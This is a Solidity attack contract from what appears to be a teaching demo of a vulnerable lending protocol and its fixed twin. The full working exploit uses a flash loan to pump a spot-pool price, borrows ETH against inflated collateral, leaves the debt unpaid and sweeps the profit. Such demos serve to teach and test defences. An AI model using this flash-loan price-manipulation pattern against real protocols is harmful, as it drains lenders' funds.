// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {DemoToken} from "./DemoToken.sol";
import {FlashLender} from "./FlashLender.sol";
import {IDemoLender} from "./IDemoLender.sol";
import {IFlashBorrower} from "./IFlashBorrower.sol";
import {SpotPool} from "./SpotPool.sol";

/// @title PriceManipulationAttacker
/// @notice ATTACK CONTRACT FOR THE DEMO. Exploits the spot-price defect of `LenderCore` in one
///         transaction:
///
///           1. flash-borrow ETH;
///           2. buy the collateral token in `SpotPool` with all of it, which multiplies the
///              pool's spot price;
///           3. post the few tokens this contract already held as collateral, now valued at the
///              pumped price, and borrow as much ETH as that allows;
///           4. sell the bought tokens back to the pool;
///           5. repay the flash loan with its fee and keep the borrowed ETH.
///
///         The debt is never repaid: the collateral left behind is worth a fraction of it.
/// @dev Works against either twin through `IDemoLender`. Fund it with some collateral tokens
///      before calling `attack`. Reverts of the lender are passed on unchanged.
contract PriceManipulationAttacker is IFlashBorrower {
    IDemoLender public immutable LENDER;
    SpotPool public immutable POOL;
    FlashLender public immutable FLASH;
    DemoToken public immutable TOKEN;
    address public immutable OWNER;

    /// @notice ETH borrowed from the lender by the last attack.
    uint256 public lastBorrowed;

    error NotOwner();
    error NotFlashLender();
    error TransferFailed();

    constructor(IDemoLender lender, SpotPool pool, FlashLender flash) {
        LENDER = lender;
        POOL = pool;
        FLASH = flash;
        TOKEN = pool.TOKEN();
        OWNER = msg.sender;
    }

    /// @notice Runs the attack with a flash loan of `flashAmount` ETH.
    function attack(uint256 flashAmount) external {
        if (msg.sender != OWNER) revert NotOwner();
        FLASH.flashLoan(flashAmount, "");
    }

    function onFlashLoan(address, uint256 amount, uint256 fee, bytes calldata) external payable {
        if (msg.sender != address(FLASH)) revert NotFlashLender();
        uint256 collateral = TOKEN.balanceOf(address(this));

        uint256 bought = POOL.swapEthForToken{value: amount}(0);

        TOKEN.approve(address(LENDER), collateral);
        LENDER.postCollateral(collateral);
        uint256 limit = LENDER.borrowLimit(address(this));
        uint256 available = address(LENDER).balance;
        lastBorrowed = limit < available ? limit : available;
        LENDER.borrow(lastBorrowed);

        TOKEN.approve(address(POOL), bought);
        POOL.swapTokenForEth(bought, 0);

        (bool ok,) = address(FLASH).call{value: amount + fee}("");
        if (!ok) revert TransferFailed();
    }

    receive() external payable {}

    function sweep() external {
        if (msg.sender != OWNER) revert NotOwner();
        (bool ok,) = OWNER.call{value: address(this).balance}("");
        if (!ok) revert TransferFailed();
    }
}
